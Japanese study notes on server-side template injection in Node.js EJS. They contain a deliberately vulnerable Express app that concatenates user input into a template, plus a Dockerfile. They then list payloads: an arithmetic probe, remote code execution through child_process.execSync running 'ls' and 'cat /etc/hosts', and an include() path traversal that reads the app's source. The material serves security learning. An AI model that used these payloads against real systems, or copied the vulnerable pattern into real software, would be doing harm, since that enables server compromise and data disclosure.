# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（nodejs EJS)

```
const express = require('express')
var bodyParser = require('body-parser');
const app = express()
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));

//Dependent of Templating engine
var ejs = require('ejs');
const port = 5063

function getHTML(input){
    console.log(input);
    var template =`<!DOCTYPE html><html><body>
    <form action="/" method="post">
        First name:<br>
    <input type="text" name="name" value="">
    <input type="submit" value="Submit">
    </form><p>Hello `+input+`</p></body></html>`
    var html =ejs.render(template,{ name: "Venus" })
    return html;
}
app.post('/', (request, response) => {
    var input = request.param('name', "")
    var html = getHTML(input)
    response.send(html);
})
app.get('/', (request, response) => {
    var html = getHTML("")
    response.send(html)
})
app.listen(port, (err) => {
if (err) {
    return console.log('something bad happened', err)
}
console.log(`server is listening on ${port}`)
})
```

- Dockerfile

```
FROM node:6
COPY src/ /home
RUN npm install
RUN npm install ejs
RUN npm install express
```

https://github.com/DiogoMRSilva/websitesVulnerableToSSTI/blob/master/javascript/EJS/

## 攻撃する方法

`<%- 7*7 %>`
`<%= 7*7 %>`

どちらでもよさげ

### RCE

`<%- global.process.mainModule.require('child_process').execSync('ls').toString() %>`

`<%- global.process.mainModule.require('child_process').execSync('cat /etc/hosts') %>`

### LFI

`<%- include('../../../app.js') %>`

## 参考

